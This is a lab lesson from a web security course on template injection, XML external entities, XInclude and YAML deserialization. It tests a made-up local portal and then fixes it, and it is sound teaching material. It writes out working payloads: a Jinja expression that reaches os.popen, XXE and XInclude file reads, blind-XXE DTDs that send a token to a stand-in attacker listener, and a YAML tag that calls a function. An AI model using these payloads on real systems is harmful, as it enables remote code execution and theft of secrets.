# Lesson 21.10: Template, XML and object injection

Module 21: Web and API security · about 100 minutes · status: reviewed · facts checked 2026-12-03

## Why this matters

On January 16, 2024, NVD published CVE-2023-22527, a template injection flaw in older versions of Atlassian's Confluence Data Center and Server. It let an attacker who had never signed in run code on the server. NVD scored it 9.8 and Atlassian 10.0. CISA added it to the Known Exploited Vulnerabilities catalog on January 24, 2024, and the catalog marks it as known to be used in ransomware campaigns. The fix was ordinary: run a version where the flaw is gone.

[Injection: when data becomes code](../08_Scripting_automation_and_version_control/08-05_injection.md) (Lesson 8.5) showed the shape behind every injection: input meant as data reaches an interpreter that reads it as instructions. Module 21 has already met three interpreters: the browser, the shell and `pickle`. This lesson adds three that live on the server: a template engine, an XML parser and a data loader. Each, misused, turns a text field into code or into a window on the server's files. For each one you'll break a lab copy of the portal, fix it, retest it, and read what the attack left behind.

## Before you start

- Recall injection from [Injection: when data becomes code](../08_Scripting_automation_and_version_control/08-05_injection.md) (Lesson 8.5), SSRF from [CSRF and SSRF](21-05_csrf-and-ssrf.md) (Lesson 21.5), and `pickle` from [Uploads, traversal and deserialization](21-06_file-handling-flaws.md) (Lesson 21.6).
- Recall the web application firewall from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9): the last example of this lesson puts the same firewall in front of the new app.
- A terminal: WSL2 Ubuntu 24.04 (or an Ubuntu 24.04 VM) as an ordinary user, with Python 3 and curl, and the venv `~/m21-venv` from [The browser security model](21-01_browser-security.md) (Lesson 21.1). The course's run used Python 3.12.3 and curl 8.5.0 on Ubuntu 24.04 under WSL2 on December 3, 2026.
- Four pinned Python packages in that venv: Jinja2, the template engine Flask uses; lxml, an XML library built on libxml2; defusedxml, a wrapper that refuses dangerous XML; and PyYAML. The next block installs them. It needs internet and no sudo, changes only `~/m21-venv`, and makes the venv first if you skipped [The browser security model](21-01_browser-security.md) (Lesson 21.1). Jinja2 3.1.6 is already there if you installed mitmproxy in 21.1.

**Linux**

```bash
# Make the Module 21 venv if it doesn't exist yet (an existing venv is kept as it is)
python3 -m venv ~/m21-venv
# Install the four packages at the versions the course ran (-q prints only problems)
~/m21-venv/bin/pip install -q Jinja2==3.1.6 lxml==6.2.1 defusedxml==0.7.1 PyYAML==6.0.4
# Print the versions now in the venv
~/m21-venv/bin/python -c "import jinja2, lxml, defusedxml, yaml; print(jinja2.__version__, lxml.__version__, defusedxml.__version__, yaml.__version__)"
```

```text
3.1.6 6.2.1 0.7.1 6.0.4
```

- For the firewall example only: ModSecurity and the Core Rule Set, installed in [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9) (`libapache2-mod-security2` and `modsecurity-crs`). Without them, skip that one block.

The portal, its settings and its users are made up, and secrets are labeled `FAKE`. The "secrets" the attacks reach are files in your own lab folder, and every payload that runs code only prints a marker line or your user name. Each app listens on `127.0.0.1` only and stops at the end of its block. Work in `~/m21lab/inject`.

You read Python in this lesson. [Reading Python and Bash scripts](../03_Linux_fundamentals/03-09_reading-python-and-bash-scripts.md) (Lesson 3.9) shows how.

## What you'll be able to do

- Find server-side template injection by its arithmetic tell, show how it reaches code, and fix it by passing input as data or by sandboxing templates users write.
- Read files through XML external entities and XInclude, get data out of a blind parser through its error messages, and fix the parser so it refuses DTDs and never runs XInclude.
- Explain why a YAML file or a signed pickle can still run code, and replace both with data-only formats.
- Read what each attack leaves in the application's log and in a web application firewall's audit log.

## Server-side template injection

### The problem

The portal lets each research group set a welcome banner above its dashboard, such as `Welcome back, polar team`. Joe Doe (`jdoe`) built the banner preview in an afternoon: it takes the text and renders it. Jordan Lee (`jlee`) wants it checked before groups can edit their own banners.

### Templates are code

A template engine fills placeholders in a page with values. Jinja writes them as `{{ ... }}`: it evaluates the expression between the braces and puts the result in the page, and `{% ... %}` runs statements such as loops. That is the design. The flaw appears when an application builds the template itself out of user input instead of passing the input in as a value. Then the user writes the expressions.

**Server-side template injection (SSTI)** is a flaw where user input becomes part of a template that the server renders, so template syntax in the input is evaluated on the server, often all the way to running code. CWE-1336 names the weakness, a child of CWE-94, code injection. It looks like XSS at first: the user's text shows up in a page. The difference is where it runs. XSS runs in a visitor's browser. SSTI runs in the server process, with the server's files and permissions.

The whole difference is one line of code. As found, the banner text is part of the template's source; as fixed, the template never changes and the text is a value it inserts:

```python
ENV.from_string('<p class="banner">' + text + '</p>').render()          # found
ENV.from_string('<p class="banner">{{ text }}</p>').render(text=text)   # fixed
```

Testers find SSTI with input that a template engine changes and plain text doesn't: `{{7*7}}` comes back as `49`. A second probe tells engines apart, because they disagree on edge cases. In Jinja, `{{7*'7'}}` repeats the string seven times, as Python does.

![Server-side template injection in one line: as found, a user's banner text is joined into the template source, so {{7*7}} is evaluated and the page shows 49; as fixed, the template never changes and the text is a value it inserts. XSS runs in a visitor's browser, SSTI in the server process with the server's files and permissions.](assets/21-10-template-is-code.svg)

### Worked example: a banner that does arithmetic

The block writes the lab app and its helpers. `portal_app.py` runs in one of three modes, `found`, `halfway` or `fixed`, on the port you give it, and logs one JSON line per request to `MODE.log`. Each section of this lesson tests a different route of the same app. `lab.sh` holds `wait_port`, `call` (curl to loopback, no proxy, silent, 5-second limit) and `post PORT PATH TYPE FILE`, which sends a file as the request body. The block starts `found` on 21001 and `fixed` on 21002 and sends each three banners.

**Linux**

```bash
# Make the lab folder with a config folder inside it, and move into it
mkdir -p ~/m21lab/inject/config && cd ~/m21lab/inject
# Write the made-up settings file the app reads at start: a FAKE export token and a FAKE cookie signing key
printf '[portal]\nexport_token = FAKE-export-7f3a\nview_signing_key = FAKE-sign-21-0001\n' > config/settings.ini
# Write the export service's one-line token file, also made up
printf 'FAKE-export-7f3a' > config/export.token
# Write portal_app.py: the made-up banner, XML import, settings and layout cookie routes, as found, halfway fixed or fixed
cat > portal_app.py <<'PY'
"""Made-up Northstar portal routes for Lesson 21.10 (teaching only; listens on 127.0.0.1).
Usage: python portal_app.py found|halfway|fixed PORT
GET /api/banner?text=T renders a banner; POST /api/import and /api/validate read XML; POST /api/settings reads YAML;
GET /api/view reads the signed layout cookie. One JSON line per request goes to MODE.log in this folder."""
import base64, configparser, hashlib, hmac, json, os, pickle, sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit
import defusedxml.ElementTree as SafeET
import yaml
from jinja2 import Environment
from lxml import etree

MODE, PORT = sys.argv[1], int(sys.argv[2])
HERE = os.path.dirname(os.path.abspath(__file__))
CFG = configparser.ConfigParser()
CFG.read(os.path.join(HERE, 'config', 'settings.ini'))
KEY = CFG['portal']['view_signing_key'].encode()
ENV = Environment(autoescape=True)
LOG = open(os.path.join(HERE, MODE + '.log'), 'a', buffering=1)


def parse_xml(body):
    """found: DTDs, external entities and XInclude on. halfway: entities off, XInclude on. fixed: no DTD at all."""
    if MODE == 'fixed':
        return SafeET.fromstring(body, forbid_dtd=True), []
    parser = etree.XMLParser(resolve_entities=(MODE == 'found'), load_dtd=True, no_network=False)
    root = etree.fromstring(body, parser)
    etree.ElementTree(root).xinclude()
    return root, [e.message for e in parser.error_log]


def sign(blob):
    return hmac.new(KEY, blob, hashlib.sha256).hexdigest()


class Portal(BaseHTTPRequestHandler):
    server_version, sys_version = 'northstar', ''

    def log_message(self, *args):
        pass

    def reply(self, status, body, ctype='application/json'):
        data = (body if isinstance(body, str) else json.dumps(body)).encode()
        self.send_response(status)
        self.send_header('Content-Type', ctype)
        self.send_header('Content-Length', str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def record(self, **event):
        LOG.write(json.dumps(dict(mode=MODE, path=urlsplit(self.path).path, **event)) + '\n')

    def do_GET(self):
        url = urlsplit(self.path)
        try:
            if url.path == '/api/banner':
                text = parse_qs(url.query).get('text', [''])[0]
                self.record(event='banner', text=text)
                if MODE == 'fixed':
                    page = ENV.from_string('<p class="banner">{{ text }}</p>').render(text=text)
                else:
                    page = ENV.from_string('<p class="banner">' + text + '</p>').render()
                return self.reply(200, page, 'text/html')
            if url.path == '/api/view':
                return self.view()
            self.reply(404, {'error': 'no such route'})
        except Exception as e:
            self.record(event='error', error=type(e).__name__)
            self.reply(500, {'error': 'internal error'})

    def view(self):
        cookie = self.headers.get('Cookie', '')
        blob64, _, sig = cookie.partition('view=')[2].split(';')[0].partition('.')
        blob = base64.urlsafe_b64decode(blob64)
        if not hmac.compare_digest(sign(blob), sig):
            self.record(event='view_refused', reason='bad signature')
            return self.reply(403, {'error': 'bad signature'})
        if MODE == 'fixed':
            try:
                view = json.loads(blob)
            except ValueError:
                self.record(event='view_refused', reason='not JSON')
                return self.reply(400, {'error': 'refused: layout must be JSON'})
        else:
            view = pickle.loads(blob)
        self.record(event='view', loaded=type(view).__name__)
        return self.reply(200, {'view': view})

    def do_POST(self):
        path = urlsplit(self.path).path
        body = self.rfile.read(int(self.headers.get('Content-Length', 0)))
        try:
            if path in ('/api/import', '/api/validate'):
                try:
                    root, warnings = parse_xml(body)
                except Exception as e:
                    self.record(event='xml_refused', error=type(e).__name__)
                    return self.reply(400, {'error': 'refused: ' + type(e).__name__})
                name = root.findtext('name') or ''
                self.record(event=path[5:], name=name[:80], warnings=len(warnings))
                if path == '/api/import':
                    return self.reply(200, {'imported': name, 'rows': root.findtext('rows')})
                return self.reply(200, {'valid': True, 'warnings': warnings})
            if path == '/api/settings':
                if MODE == 'fixed':
                    try:
                        data = yaml.safe_load(body)
                    except yaml.YAMLError as e:
                        self.record(event='settings_refused', error=type(e).__name__)
                        return self.reply(400, {'error': 'refused: not plain YAML data'})
                    if not isinstance(data, dict) or not all(isinstance(v, (str, int, bool)) for v in data.values()):
                        return self.reply(400, {'error': 'refused: settings are names and simple values'})
                else:
                    data = yaml.load(body, Loader=yaml.Loader)
                self.record(event='settings', keys=sorted(data))
                return self.reply(200, {'saved': sorted(data)})
            self.reply(404, {'error': 'no such route'})
        except Exception as e:
            self.record(event='error', error=type(e).__name__)
            self.reply(500, {'error': 'internal error'})


ThreadingHTTPServer(('127.0.0.1', PORT), Portal).serve_forever()
PY
# Write lab.sh: wait_port, call (curl to loopback with no proxy) and post PORT PATH TYPE FILE
cat > lab.sh <<'SH'
# Helpers for this lesson: everything on 127.0.0.1.
wait_port() { for i in $(seq 50); do (echo > /dev/tcp/127.0.0.1/$1) 2>/dev/null && return; sleep 0.2; done; echo "port $1 not ready"; }
call() { curl --noproxy '*' -s -m 5 "$@"; }
post() { call -H "Content-Type: $3" --data-binary "@$4" "http://127.0.0.1:$1$2"; }
SH
# Load the helpers into this shell and start fresh logs
. ./lab.sh && rm -f found.log halfway.log fixed.log
# Start the found service on 21001 in the background, its printed output going to found.out
~/m21-venv/bin/python -u portal_app.py found 21001 > found.out 2>&1 & FOUND=$!
# Start the fixed service on 21002 in the background, its printed output going to fixed.out
~/m21-venv/bin/python -u portal_app.py fixed 21002 > fixed.out 2>&1 & FIXED=$!
# Wait until both answer
wait_port 21001; wait_port 21002
# For each port, send an ordinary banner and two that hold template expressions (-G puts the encoded text in the URL)
for p in 21001 21002; do echo "--- port $p"; for t in 'Welcome back, polar team' 'Welcome {{7*7}}' "Welcome {{7*'7'}}"; do call -G --data-urlencode "text=$t" http://127.0.0.1:$p/api/banner; echo; done; done
# Stop both services and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
```

```text
--- port 21001
<p class="banner">Welcome back, polar team</p>
<p class="banner">Welcome 49</p>
<p class="banner">Welcome 7777777</p>
--- port 21002
<p class="banner">Welcome back, polar team</p>
<p class="banner">Welcome {{7*7}}</p>
<p class="banner">Welcome {{7*&#39;7&#39;}}</p>
```

The found service answered `49` and `7777777`: the engine evaluated the text, and the second answer is the one Jinja gives. The fixed service printed exactly what was typed, with the quotes encoded as `&#39;`. Autoescaping was on in both modes. It encodes the values a template inserts, and in the found mode the attack isn't a value. It's the template.

### From arithmetic to code

`49` is harmless. What it proves isn't. A Jinja expression can follow attributes from any object it can reach, and Python objects lead almost everywhere. Jinja puts a few helpers into every template, such as `lipsum`, a function that makes placeholder text. Every Python function carries `__globals__`, the global names of the module that defined it, and the module that defines `lipsum` imports `os`. So one expression walks from a helper to `os.popen`, which runs a shell command and returns its output.

### Worked example: from a banner to a shell command

The block sends that expression with the harmless command `id -un`, which prints the user the server runs as. Then `sandbox.py` renders the same text twice: in an ordinary Jinja environment, and in `SandboxedEnvironment`, Jinja's environment for templates written by people you don't trust. Last, it shows what the found service logged for every banner so far.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/inject && . ./lab.sh
# Start the found service in the background
~/m21-venv/bin/python -u portal_app.py found 21001 > found.out 2>&1 & FOUND=$!
# Wait until it answers
wait_port 21001
# Send a banner whose expression reaches os.popen through lipsum and runs id -un
call -G --data-urlencode "text={{ lipsum.__globals__['os'].popen('id -un').read() }}" http://127.0.0.1:21001/api/banner; echo
# Stop the service and wait for it to exit
kill $FOUND; wait 2>/dev/null
# Write sandbox.py: render one text in Jinja's ordinary environment and in its sandboxed environment
cat > sandbox.py <<'PY'
"""Render one banner text with Jinja's ordinary and sandboxed environments (teaching tool)."""
import sys
from jinja2 import Environment
from jinja2.sandbox import SandboxedEnvironment
for env in (Environment(autoescape=True), SandboxedEnvironment(autoescape=True)):
    try:
        out = env.from_string('<p>' + sys.argv[1] + '</p>').render().replace('\n', ' ')
    except Exception as e:
        out = '%s: %s' % (type(e).__name__, e)
    print('%-21s %s' % (type(env).__name__, out))
PY
# Render the same expression in both environments
~/m21-venv/bin/python sandbox.py "{{ lipsum.__globals__['os'].popen('id -un').read() }}"
# Show the banner texts the found service logged
grep '"banner"' found.log
```

```text
<p class="banner">learner
</p>
Environment           <p>learner </p>
SandboxedEnvironment  SecurityError: access to attribute '__globals__' of 'function' object is unsafe.
{"mode": "found", "path": "/api/banner", "event": "banner", "text": "Welcome back, polar team"}
{"mode": "found", "path": "/api/banner", "event": "banner", "text": "Welcome {{7*7}}"}
{"mode": "found", "path": "/api/banner", "event": "banner", "text": "Welcome {{7*'7'}}"}
{"mode": "found", "path": "/api/banner", "event": "banner", "text": "{{ lipsum.__globals__['os'].popen('id -un').read() }}"}
```

The server ran `id -un` and put its answer into the banner: `learner` in the course's run, your own user name in yours. That is remote code execution through a welcome message. Whatever the server's account can do, the banner field can now do. The sandbox refused at the first step, reading `__globals__` from a function. The found service's log holds the whole story: the ordinary banner, two probes, then the payload, each with its exact text, and nothing flagged any of them.

### Fixing it

The fixed mode shows the fix: never build a template out of input. Templates are code that developers write and review; text from users is data, passed in with `render()`. Escaping doesn't help, because nothing is wrong with the values: the template itself is the attack.

Some products do need templates written by users, such as the email templates of a reporting system, which is the example Jinja's documentation gives for its sandbox. Then render them in `SandboxedEnvironment`. It treats attributes that start with an underscore as private and blocks Python internals, raising `SecurityError`. Jinja's documentation also says the sandbox alone is not a solution for perfect security: a small template can produce enormous output, so the application needs CPU and memory limits, has to catch errors, and should pass the template only the data it needs.

The log is the defender's view. The found service recorded every banner text it rendered, so the attack sits in plain sight in `found.log`. Template syntax in a field that should hold a sentence (`{{`, `{%`, `__globals__`) is a good hunting query, and a `SecurityError` from a sandbox is worth an alert: ordinary users never write `__globals__`.

### Check your understanding

1. Both modes had autoescaping turned on. Why didn't it stop the found mode's injection?
2. A tester sends `{{7*7}}` to a field and gets `{{7*7}}` back. Does that prove the field is safe?
3. In the payload, what does `lipsum.__globals__` give the attacker, and where in that chain did the sandbox stop?

## XML external entities and XInclude

### The problem

Partner sites send dataset descriptions to the portal as XML: a name and a row count. The import route answers with what it imported. A second route, which partners use to check a file before they send it, answers only whether the file is valid. Both read the XML with lxml, using options Joe copied from an old example.

### Entities, DTDs and XXE

XML lets a document define its own shorthand. A **Document type definition (DTD)** is the part of an XML document, or a separate file it points to, that declares the document's structure and its entities: names the parser replaces with text wherever `&name;` appears. An entity's text can be written inside the document, or, with the keyword `SYSTEM` and a URI, come from outside it: a file, or in some parsers a URL.

**XML external entity (XXE) injection** is a flaw where an XML parser resolves entities from untrusted input whose definitions point outside the document, so the document pulls local files or remote content into the data the application reads. CWE-611 names the weakness. OWASP's XXE Prevention Cheat Sheet lists what it gives an attacker: local files, server-side request forgery when the parser can fetch URLs, and denial of service. Its first rule is to disable DTDs wherever possible.

Parsers differ, and so do versions of one parser. Python's built-in XML modules sit on Expat, which by default reads no local files and opens no network connections. lxml's documentation says lxml 6.1 changed the default of its `resolve_entities` option from `True` to `'internal'`, which expands only entities written inside the document. The found mode turns external entities back on with `resolve_entities=True`, the kind of option that survives in old examples.

### Worked example: classic XXE

The block writes an ordinary dataset description and a hostile one whose name is an entity defined as the contents of the app's settings file. It sends both to found and fixed, saves the found service's answer to the hostile file as `stolen.json` (an attacker would keep it), and then parses the hostile file with two parsers outside the app: Python's built-in `xml.etree` and lxml with its defaults.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/inject && . ./lab.sh
# Write normal.xml, an ordinary dataset description
printf '<dataset><name>arctic-seq</name><rows>48211</rows></dataset>\n' > normal.xml
# Write xxe.xml: a DTD that defines the entity cfg as the settings file's contents, then the name &cfg;
printf '<?xml version="1.0"?>\n<!DOCTYPE dataset [<!ENTITY cfg SYSTEM "file://%s/config/settings.ini">]>\n<dataset><name>&cfg;</name><rows>1</rows></dataset>\n' "$PWD" > xxe.xml
# Show the hostile file, with your home folder shortened to ~
sed "s#$HOME#~#" xxe.xml
# Start the found service on 21001 in the background
~/m21-venv/bin/python -u portal_app.py found 21001 > found.out 2>&1 & FOUND=$!
# Start the fixed service on 21002 in the background
~/m21-venv/bin/python -u portal_app.py fixed 21002 > fixed.out 2>&1 & FIXED=$!
# Wait until both answer
wait_port 21001; wait_port 21002
# For each port, import both files
for p in 21001 21002; do echo "--- port $p"; for f in normal.xml xxe.xml; do post $p /api/import application/xml $f; echo; done; done
# Save the found service's answer to the hostile file, as an attacker would
post 21001 /api/import application/xml xxe.xml > stolen.json
# Stop both services and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
# Parse xxe.xml with Python's built-in xml.etree, then with lxml's default parser
~/m21-venv/bin/python -c "
import xml.etree.ElementTree as ET
from lxml import etree
for name, parse in (('xml.etree', ET.parse), ('lxml default', etree.parse)):
    try:
        print(name, '->', repr(parse('xxe.xml').getroot().findtext('name')))
    except Exception as e:
        print(name, '->', type(e).__name__ + ':', e)"
```

```text
<?xml version="1.0"?>
<!DOCTYPE dataset [<!ENTITY cfg SYSTEM "file://~/m21lab/inject/config/settings.ini">]>
<dataset><name>&cfg;</name><rows>1</rows></dataset>
--- port 21001
{"imported": "arctic-seq", "rows": "48211"}
{"imported": "[portal]\nexport_token = FAKE-export-7f3a\nview_signing_key = FAKE-sign-21-0001\n", "rows": "1"}
--- port 21002
{"imported": "arctic-seq", "rows": "48211"}
{"error": "refused: DTDForbidden"}
xml.etree -> ParseError: undefined entity &cfg;: line 3, column 15
lxml default -> XMLSyntaxError: Entity 'cfg' not defined, line 3, column 21 (xxe.xml, line 3)
```

The found service pasted the whole settings file into the dataset name and sent it back: the export token and the cookie signing key, from a file no route was ever meant to serve. The fixed service refused the document the moment it saw a DOCTYPE, and imported the ordinary file as before.

The last two lines are the comparison. Python's built-in parser left `&cfg;` undefined and raised an error, and lxml 6.2.1 with its defaults did the same. Both defaults are safe. The found code was vulnerable because of an option it set, and a library's safe default protects you only until someone sets an option, or deploys a version from before the default changed.

### XInclude: no DTD needed

Joe's first fix was the one-line change lxml's own FAQ recommends for untrusted input: `resolve_entities=False`. That is the `halfway` mode. It closes the entity route, but the found code also does something else with every document it receives: it calls `xinclude()`.

**XInclude** is a W3C standard for assembling one XML document from others: an `xi:include` element names a resource with `href`, and the processor replaces the element with that resource, parsed as XML or, with `parse="text"`, inserted as plain text. It needs no DTD and no entity. OWASP's cheat sheet says to keep XInclude disabled unless it's explicitly required, because it can load resources independently of DTD settings. It also matters when the attacker controls only one field of a document the application builds itself: a DOCTYPE has to come first in a document, but an `xi:include` element can sit anywhere.

### Worked example: XInclude past the first fix

The block writes a file whose name element is an `xi:include` of the export token file, and sends it and the classic `xxe.xml` to the halfway service on 21004 and to the fixed service.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/inject && . ./lab.sh
# Write xinclude.xml: the name element includes the export token file as plain text, with no DTD anywhere
printf '<dataset xmlns:xi="http://www.w3.org/2001/XInclude"><name><xi:include parse="text" href="file://%s/config/export.token"/></name><rows>1</rows></dataset>\n' "$PWD" > xinclude.xml
# Start the halfway service on 21004 in the background
~/m21-venv/bin/python -u portal_app.py halfway 21004 > halfway.out 2>&1 & HALF=$!
# Start the fixed service on 21002 in the background
~/m21-venv/bin/python -u portal_app.py fixed 21002 > fixed.out 2>&1 & FIXED=$!
# Wait until both answer
wait_port 21004; wait_port 21002
# For each port, import the classic file and the XInclude file
for p in 21004 21002; do echo "--- port $p"; for f in xxe.xml xinclude.xml; do post $p /api/import application/xml $f; echo; done; done
# Stop both services and wait for them to exit
kill $HALF $FIXED; wait 2>/dev/null
```

```text
--- port 21004
{"imported": "", "rows": "1"}
{"imported": "FAKE-export-7f3a", "rows": "1"}
--- port 21002
{"error": "refused: DTDForbidden"}
{"imported": "", "rows": "1"}
```

The halfway service's first answer shows the entity fix working: `&cfg;` stayed unexpanded and the name came back empty. The second shows the door it left open: the `xi:include` element pulled in the export token, with no DTD anywhere in the document. The fixed service refused the DOCTYPE and treated the `xi:include` element as an ordinary element, so that name came back empty.

### Blind XXE

The validate route never echoes the document, so an entity's contents never come back in the answer. That makes XXE blind, not safe. Attackers have two ways to get data out of a blind parser, and both use parameter entities, written `%name;`, which are entities that work inside DTDs. The out-of-band way is a DTD that makes the parser request a URL with the stolen text in it, so the data arrives at the attacker's server. CWE-611 describes this kind of crafted DTD forcing outgoing HTTP requests. The error-based way is a DTD that builds a file name out of the stolen text and asks the parser to open it, so the text comes back inside the error message.

Both need a DTD the attacker controls: a URL the server will fetch, or a file already on the server, which in a real attack might arrive through an upload like the ones in [Uploads, traversal and deserialization](21-06_file-handling-flaws.md) (Lesson 21.6). The lab's `shared.dtd` stands for such a file. The block tries the out-of-band way first, with a listener on 21009 standing for the attacker's server, then the error-based way.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/inject && . ./lab.sh && mkdir -p attacker
# Write attacker/oob.dtd (up to EOF): %file; holds the token, and the entity send names a URL on port 21009 that carries it
cat > attacker/oob.dtd <<EOF
<!ENTITY % file SYSTEM "file://$PWD/config/export.token">
<!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'http://127.0.0.1:21009/?d=%file;'>">
%wrap;
%send;
EOF
# Write shared.dtd (up to EOF): the same, but the entity oops names a file path that can't exist, built from the token
cat > shared.dtd <<EOF
<!ENTITY % file SYSTEM "file://$PWD/config/export.token">
<!ENTITY % wrap "<!ENTITY &#x25; oops SYSTEM 'file:///nonexistent/%file;'>">
%wrap;
%oops;
EOF
# Write blind-oob.xml, which loads its DTD from the listener
printf '<?xml version="1.0"?>\n<!DOCTYPE dataset [<!ENTITY %% ext SYSTEM "http://127.0.0.1:21009/oob.dtd"> %%ext;]>\n<dataset><name>x</name></dataset>\n' > blind-oob.xml
# Write blind-error.xml, which loads shared.dtd from disk
printf '<?xml version="1.0"?>\n<!DOCTYPE dataset [<!ENTITY %% ext SYSTEM "file://%s/shared.dtd"> %%ext;]>\n<dataset><name>x</name></dataset>\n' "$PWD" > blind-error.xml
# Start the stand-in attacker server on 21009, serving the attacker folder and logging every request to listener.log
python3 -m http.server 21009 --bind 127.0.0.1 --directory attacker > listener.log 2>&1 & LISTEN=$!
# Start the found service in the background
~/m21-venv/bin/python -u portal_app.py found 21001 > found.out 2>&1 & FOUND=$!
# Wait until both answer
wait_port 21009; wait_port 21001
# Ask the validate route about each file
for f in normal.xml blind-oob.xml blind-error.xml; do echo "--- $f"; post 21001 /api/validate application/xml $f; echo; done
# Stop the service and the listener and wait for them to exit
kill $FOUND $LISTEN; wait 2>/dev/null
# Show every request the listener received
echo '--- listener.log:'; cat listener.log
# Show the version of libxml2, the C library lxml parses with
~/m21-venv/bin/python -c "from lxml import etree; print('libxml2', etree.LIBXML_VERSION)"
```

```text
--- normal.xml
{"valid": true, "warnings": []}
--- blind-oob.xml
{"valid": true, "warnings": ["failed to load \"http://127.0.0.1:21009/oob.dtd\": No such file or directory"]}
--- blind-error.xml
{"valid": true, "warnings": ["failed to load \"file:///nonexistent/FAKE-export-7f3a\": No such file or directory"]}
--- listener.log:
libxml2 (2, 14, 6)
```

The validate route returned no part of any document, only `valid` and the parser's warnings, which Joe added so partners could debug their files. That list was enough. The parser tried to open `file:///nonexistent/FAKE-export-7f3a`, and the warning carried the token out.

The out-of-band file failed here, and the output says how: the parser reported that it couldn't load `http://127.0.0.1:21009/oob.dtd` as if the URL were a missing file, and the listener's log is empty. This build of libxml2, 2.14.6, didn't fetch the URL. That is a fact about one build and not a defense: CWE-611 describes crafted DTDs forcing outgoing HTTP requests, and a parser that can fetch a DTD can be pointed at internal addresses too, which is SSRF through XML. Never count on a missing feature that the next update can bring back.

### Fixing the parser

The fixed mode uses defusedxml's version of `xml.etree` with `forbid_dtd=True`, so any document with a DOCTYPE is refused before an entity is read, and it never runs XInclude, so an `xi:include` element is just an element with an odd name. defusedxml's defaults already refuse entity declarations and external references; `forbid_dtd` goes further, as OWASP's first rule asks, and its project page says it rejects prohibited constructs without replacing your own size limits. If you must keep lxml, keep `resolve_entities` off, keep `no_network=True` and `load_dtd=False`, and never call `xinclude()` on a document you received. Try it Part 2 builds that parser.

What the attacks left behind is worth a look. `found.log` holds the stolen settings text, because the app logged the dataset name it imported: an XXE makes the victim's own logs a copy of the stolen data, so treat them as sensitive once you find one. On the wire, a partner's ordinary file has no DOCTYPE at all. Request bodies containing `<!DOCTYPE`, `<!ENTITY`, `SYSTEM` or `xi:include` on a route whose callers never send them are a cheap and precise hunting query.

### Check your understanding

4. lxml 6.2.1 with its defaults refused the classic payload. Why is "the library's default is safe now" still not enough for this portal?
5. The halfway mode turned entities off. Which line of the found code did it leave in place, and what did that let through?
6. The validate route never echoes the document. How did the token still leave, and what could the app have done differently with parser warnings?

## Deserialization formats and signatures

### The problem

Two more features. Researchers upload their analysis settings as YAML, and the portal remembers each person's dashboard layout in a cookie: a pickled Python object, signed with a key so that users can't edit it. Joe argues that [Uploads, traversal and deserialization](21-06_file-handling-flaws.md) (Lesson 21.6)'s flaw doesn't apply to either. YAML isn't pickle, and the cookie is signed.

### Formats that build objects

[Uploads, traversal and deserialization](21-06_file-handling-flaws.md) (Lesson 21.6) defined insecure deserialization with `pickle`. The same flaw lives in any format that can name a type or a function to build. YAML is the usual surprise: it's a data format, but PyYAML's full loader understands tags such as `!!python/object/apply:`, which mean "call this function with these arguments". PyYAML's own notes say `yaml.load` has been unsafe since the first release in 2006, and since version 5.1 a call without an explicit `Loader` warns. `yaml.Loader` is another name for `UnsafeLoader`. `safe_load` builds only plain data: strings, numbers, lists and mappings. `FullLoader` was meant to sit in between, but the same page says exploits kept turning up and tells you not to use it on untrusted data. OWASP's Deserialization Cheat Sheet gives the same advice for untrusted YAML: `safe_load`, and no custom constructors that create arbitrary objects.

Java and PHP have the same flaw in their native formats. In Java, an attacker rarely gets to name one function. Instead they reuse classes already on the application's classpath. A **Gadget chain** is a sequence of classes already present in an application whose code runs automatically while an object is rebuilt, linked so that deserializing the attacker's data ends in an action such as running a command. Because the gadgets are the application's own libraries, CWE-502 calls a class allowlist alone insufficient, since new gadgets keep being found, and OWASP warns that filtering doesn't make arbitrary untrusted deserialization safe. Serialized objects are easy to spot in traffic: Java's begin with the bytes `AC ED 00 05`, `rO0` in Base64, and Base64 pickle data often starts with `gASV`.

### Worked example: a settings file that calls a function

The block writes an ordinary settings file and one whose `layout` value is a YAML tag that calls `print` with a marker line, sends both to found and fixed, and shows what each service printed.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/inject && . ./lab.sh
# Write settings-ok.yaml, ordinary analysis settings
printf 'layout: compact\nrows_per_page: 50\nshow_alerts: true\n' > settings-ok.yaml
# Write settings-evil.yaml: the layout value is a tag that tells a full loader to call print
printf 'layout: !!python/object/apply:builtins.print ["MARKER: the YAML loader called print"]\nrows_per_page: 50\n' > settings-evil.yaml
# Start the found service on 21001 in the background, its printed output going to found.out
~/m21-venv/bin/python -u portal_app.py found 21001 > found.out 2>&1 & FOUND=$!
# Start the fixed service on 21002 in the background
~/m21-venv/bin/python -u portal_app.py fixed 21002 > fixed.out 2>&1 & FIXED=$!
# Wait until both answer
wait_port 21001; wait_port 21002
# For each port, send both settings files
for p in 21001 21002; do echo "--- port $p"; for f in settings-ok.yaml settings-evil.yaml; do post $p /api/settings application/x-yaml $f; echo; done; done
# Stop both services and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
# Show what each service printed while it ran
echo '--- found.out:'; cat found.out; echo '--- fixed.out:'; cat fixed.out
```

```text
--- port 21001
{"saved": ["layout", "rows_per_page", "show_alerts"]}
{"saved": ["layout", "rows_per_page"]}
--- port 21002
{"saved": ["layout", "rows_per_page", "show_alerts"]}
{"error": "refused: not plain YAML data"}
--- found.out:
MARKER: the YAML loader called print
--- fixed.out:
```

The ordinary file saved the same way on both. With the hostile file, the found service called `print` while it read the YAML, and `found.out` holds the marker. Its answer gives no hint: `layout` became the value `print` returned, `None`, and the service saved it like any other setting. The fixed service refused the tag, because `safe_load` has no constructor for it.

### A signature proves who wrote it, not what it does

